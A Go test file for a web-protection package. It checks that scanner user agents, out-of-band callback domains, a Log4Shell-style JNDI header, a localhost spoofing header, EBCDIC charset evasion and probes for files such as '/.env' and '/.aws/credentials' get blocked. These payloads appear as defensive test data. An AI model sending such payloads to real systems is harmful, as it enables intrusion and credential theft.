package scanprotect

import (
	"fmt"
	"net/http"
	"net/http/httptest"
	"strings"
	"testing"
	"time"
)

const (
	artexToken  = "oob_0123456789abcdef0123456789abcdef"
	artexDomain = "oob-0123456789abcdef0123456789abcdef.callback.example"
	interactsh  = "c58bduhe008dovpvhvugcfemp9yyyyyyn.oast.fun"
)

func TestAttackToolUserAgents(t *testing.T) {
	for userAgent, want := range map[string]bool{
		"Fuzz Faster U Fool v2.3.0":                true,
		"sqlmap/1.9.9#stable (https://sqlmap.org)": true,
		"recon-readonly":                           true,
		"gobuster/3.6":                             true,
		"feroxbuster/2.10.0":                       true,
		"Wfuzz/3.1.0":                              true,
		"WPScan v3.8.25 (https://wpscan.com/wordpress-security-scanner)":     true,
		"Nuclei - Open-source project (github.com/projectdiscovery/nuclei)":  true,
		"httpx - Open-source project (github.com/projectdiscovery/httpx)":    true,
		"Mozilla/5.00 (Nikto/2.5.0) (Evasions:None) (Test:Port Check)":       true,
		"Mozilla/5.0 (spa-api-recon spider)":                                 true,
		"python-httpx/0.28.1":                                                false,
		"Mozilla/5.0 (X11; Linux x86_64) HeadlessChrome/140.0 Safari/537.36": false, //Also used for previews and monitoring
		"NucleiMedicine/1.0": false,
	} {
		p, _, _ := newTestProtector(t, nil)
		if got := p.ShouldBlock(request("/", userAgent), "198.51.100.1"); got != want {
			t.Errorf("%q: got %v, want %v", userAgent, got, want)
		}
	}
}

func TestCallbackAddressesAndEvasion(t *testing.T) {
	with := func(path string, header string, value string) *http.Request {
		r := request(path, browser)
		if header != "" {
			r.Header.Set(header, value)
		}
		return r
	}
	for name, test := range map[string]struct {
		request *http.Request
		want    bool
	}{
		"ARTEX URL in query":     {with("/fetch?url=http%3A%2F%2Fevil.example%2Foob%2F"+artexToken, "", ""), true},
		"ARTEX domain in query":  {with("/fetch?url=http://"+artexDomain+"/", "", ""), true},
		"Interactsh in query":    {with("/fetch?url=http://"+interactsh, "", ""), true},
		"ARTEX token in path":    {with("/proxy/"+artexToken, "", ""), true},
		"Interactsh in header":   {with("/", "X-Api-Version", "${jndi:ldap://"+interactsh+"/a}"), true},
		"link from such a page":  {with("/", "Referer", "https://"+interactsh+"/"), false},
		"name of the service":    {with("/search?q=what+is+oast.fun", "", ""), false},
		"short token":            {with("/items/oob_1234", "", ""), false},
		"other long subdomain":   {with("/?img=https://d111111abcdef8000000.cloudfront.net/a.png", "", ""), false},
		"pretends to be local":   {with("/admin", "X-Custom-IP-Authorization", "127.0.0.1"), true},
		"normal proxy header":    {with("/admin", "X-Forwarded-For", "127.0.0.1"), false},
		"IBM037 body":            {with("/", "Content-Type", "application/x-www-form-urlencoded; charset=ibm037"), true},
		"quoted IBM500 body":     {with("/", "Content-Type", `application/x-www-form-urlencoded; charset="IBM500"`), true},
		"UTF-8 body":             {with("/", "Content-Type", "application/x-www-form-urlencoded; charset=utf-8"), false},
		"UTF-16 body, e.g. SOAP": {with("/", "Content-Type", "text/xml; charset=utf-16le"), false},
	} {
		p, _, _ := newTestProtector(t, nil)
		if got := p.ShouldBlock(test.request, "198.51.100.1"); got != test.want {
			t.Errorf("%s: got %v, want %v", name, got, test.want)
		}
	}
	if bodyAttack([]byte(`{"url":"http://`+artexDomain+`/"}`)) == "" {
		t.Error("callback address in a body not found")
	}
	if attack := bodyAttack([]byte(`{"note":"interact.sh and oast.fun are used by scanners"}`)); attack != "" {
		t.Errorf("text about such services: %s", attack)
	}
}

// Single page applications answer every path with status 200
func TestServedTrapPaths(t *testing.T) {
	for name, test := range map[string]struct {
		paths  []string
		status int
		want   bool
	}{
		"secret files":           {[]string{"/.env", "/.env.production"}, 200, true},
		"redirected":             {[]string{"/.aws/credentials", "/.npmrc"}, 302, true},
		"one file repeatedly":    {[]string{"/.env", "/.env"}, 200, false},
		"Git client":             {[]string{"/.git/HEAD", "/.git/config", "/.git/index"}, 200, false},
		"service that is hosted": {[]string{"/containers/json", "/images/json"}, 200, false},
		"upstream is down":       {[]string{"/.env", "/.npmrc"}, 502, false},
		"normal pages":           {[]string{"/", "/about", "/docs/.env"}, 200, false},
	} {
		p, _, _ := newTestProtector(t, nil)
		for _, path := range test.paths {
			p.ObserveResponse(request(path, browser), "test.local", "198.51.100.1", test.status)
		}
		if got := len(p.Bans()) == 1; got != test.want {
			t.Errorf("%s: got %v, want %v", name, got, test.want)
		}
	}
}

func TestAttackProbes(t *testing.T) {
	limit := func(count int) func(*Settings) {
		return func(settings *Settings) { settings.MaxAttackProbes = count }
	}
	attack := func(p *Protector, ip string, probe string) {
		p.ObserveAttack(request("/item", browser), "test.local", ip, probe)
	}

	p, now, _ := newTestProtector(t, limit(5))
	for range 100 {
		attack(p, "198.51.100.1", "same")
	}
	for i := range 4 {
		attack(p, "198.51.100.2", fmt.Sprint(i))
		attack(p, "10.0.0.1", fmt.Sprint("a", i))
		attack(p, "10.0.0.1", fmt.Sprint("b", i))
	}
	*now = now.Add(61 * time.Second)
	attack(p, "198.51.100.2", "4")
	if bans := p.Bans(); len(bans) != 0 {
		t.Fatalf("banned too early: %v", bans)
	}
	for i := range 4 {
		attack(p, "198.51.100.2", fmt.Sprint(i))
	}
	if bans := p.Bans(); len(bans) != 1 || bans[0].Source != "198.51.100.2" || !strings.Contains(bans[0].Reason, "5 different attacks") {
		t.Errorf("got %v, want a ban of 198.51.100.2", bans)
	}

	//Off by default, also for settings that were saved by an older version
	p, _, _ = newTestProtector(t, nil)
	for i := range 100 {
		attack(p, "198.51.100.1", fmt.Sprint(i))
	}
	if len(p.Bans()) != 0 {
		t.Error("banned although it is off")
	}
	for _, count := range []int{-1, 1, 2, maxAttackProbes + 1} {
		settings := DefaultSettings()
		settings.MaxAttackProbes = count
		if p.SetSettings(settings) == nil {
			t.Errorf("limit %d accepted", count)
		}
	}
	var none *Protector
	none.ObserveAttack(httptest.NewRequest("GET", "/", nil), "", "", "x")
}
